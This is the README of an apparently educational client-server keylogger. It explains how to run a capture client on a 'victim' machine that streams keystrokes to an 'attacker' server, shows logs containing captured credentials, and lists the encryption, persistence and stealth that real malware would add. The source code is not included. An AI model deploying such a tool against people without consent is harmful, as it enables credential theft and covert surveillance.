# Keylogger Project

A client-server keylogger system for educational purposes. This project demonstrates how keyboard input can be captured on a client device and transmitted to a remote server for logging and analysis.

## ⚠️ WARNING

**This software is for educational purposes only. Unauthorized use of keyloggers is illegal and unethical. Only use this software on systems you own or have explicit written permission to test.**

## Architecture

The system consists of two components:

1. **Client (`client.py`)**: Runs on the victim's device, captures keyboard input, and sends it to the server
2. **Server (`server.py`)**: Runs on the attacker's device, receives keystrokes, logs them, and generates reports

## Installation

1. Install Python 3.7 or higher
2. Install dependencies:
```bash
pip install -r requirements.txt
```

**Note**: On Linux, you may need to install additional dependencies:
```bash
sudo apt-get install python3-xlib
```

On macOS, you may need to grant Terminal/iTerm accessibility permissions in System Preferences.

## Usage

### Starting the Server

On the attacker's machine, start the server:

```bash
python3 server.py --host 0.0.0.0 --port 9999
```

Options:
- `--host`: Server hostname/IP (default: 0.0.0.0 for all interfaces)
- `--port`: Server port (default: 9999)
- `--log-dir`: Directory for log files (default: logs)

### Starting the Client

On the victim's machine, start the client:

```bash
python3 client.py --host <SERVER_IP> --port 9999
```

Options:
- `--host`: Server IP address or hostname
- `--port`: Server port (default: 9999)

**Note**: For testing on the same machine, use `localhost` as the host.

## Use Case Scenario

### Scenario: Corporate Espionage Detection Exercise

**Context**: A security team is conducting a penetration test to assess the organization's ability to detect and respond to keylogging attacks.

**Setup**:
1. **Attacker Machine (192.168.1.100)**:
   - Security researcher runs the server: `python3 server.py --host 0.0.0.0 --port 9999`
   - Server listens for incoming connections and logs all received keystrokes

2. **Victim Machine (192.168.1.50)**:
   - A test workstation where the client keylogger is deployed
   - Client connects to server: `python3 client.py --host 192.168.1.100 --port 9999`
   - Client begins capturing all keyboard input

**Attack Flow**:
1. Victim user types credentials, emails, and other sensitive information
2. Client captures each keystroke with timestamp
3. Keystrokes are transmitted in real-time to the server
4. Server logs keystrokes to files and displays them in the console

**Logging Example**:

The server generates logs in the format:
```
On 2025-01-15, from 13:00:00 to 14:30:45, a series of keys were pressed:
- User typed email credentials
- User composed sensitive email
- User accessed confidential documents
```

**Log Files**:
- Location: `logs/` directory
- Format: `{hostname}_{YYYYMMDD}.log`
- Content: Timestamped keystroke sequence

**Session Summary**:
When a client disconnects, the server automatically generates a summary:
```
============================================================
Session Summary for victim-pc-01
============================================================
Date: 2025-01-15
Time Range: 13:00:00 to 14:30:45
Total Keystrokes: 1,247
Keystroke Sequence: [user@example.com][Tab]password123[Enter]...
============================================================
```

## Features

### Client Features
- Real-time keystroke capture
- Automatic reconnection on connection loss
- Buffering of keystrokes when disconnected
- Cross-platform support (Windows, macOS, Linux)
- Minimal resource usage

### Server Features
- Multi-client support (handles multiple victims simultaneously)
- Timestamped logging with date/time ranges
- Session summaries on client disconnect
- Persistent log files organized by hostname and date
- Real-time console output

## Logging Format

### Console Output
```
[victim-pc-01] 13:05:23: h
[victim-pc-01] 13:05:23: e
[victim-pc-01] 13:05:23: l
[victim-pc-01] 13:05:23: l
[victim-pc-01] 13:05:23: o
[victim-pc-01] 13:05:24: [space]
[victim-pc-01] 13:05:24: w
```

### Log File Format
```
[2025-01-15 13:05:23] h
[2025-01-15 13:05:23] e
[2025-01-15 13:05:23] l
[2025-01-15 13:05:23] l
[2025-01-15 13:05:23] o
[2025-01-15 13:05:24] [space]
[2025-01-15 13:05:24] w
```

## Security Considerations

1. **No Encryption**: This implementation does not encrypt data in transit. In a real attack, encryption would be used to avoid detection.

2. **No Persistence**: The client does not automatically start on boot. Real malware would implement persistence mechanisms.

3. **No Stealth**: The client makes no attempt to hide its presence. Real keyloggers would use rootkit techniques.

4. **Network Detection**: The network traffic is easily detectable. Real malware would use encrypted channels and C2 protocols.

## Testing

### Local Testing
1. Terminal 1: `python3 server.py`
2. Terminal 2: `python3 client.py --host localhost`
3. Type in Terminal 2 and observe output in Terminal 1
4. Press ESC in Terminal 2 to stop

### Network Testing
1. Ensure firewall allows connections on port 9999
2. Start server on attacker machine
3. Start client on victim machine with server's IP
4. Verify connectivity and logging

## Troubleshooting

### Client cannot connect
- Check firewall settings
- Verify server IP and port
- Ensure server is running and listening

### No keystrokes captured (macOS)
- Grant Terminal/iTerm accessibility permissions:
  - System Preferences → Security & Privacy → Privacy → Accessibility
  - Add Terminal/iTerm and enable it

### No keystrokes captured (Linux)
- Install required dependencies: `sudo apt-get install python3-xlib`
- Run with appropriate permissions

## Legal and Ethical Notice

This software is provided for educational purposes as part of a cybersecurity course. Using keyloggers without authorization is:
- **Illegal** in most jurisdictions
- **Unethical** and violates privacy
- **Prohibited** by most terms of service

Always obtain written permission before testing on any system you do not own.

## License

Educational use only.

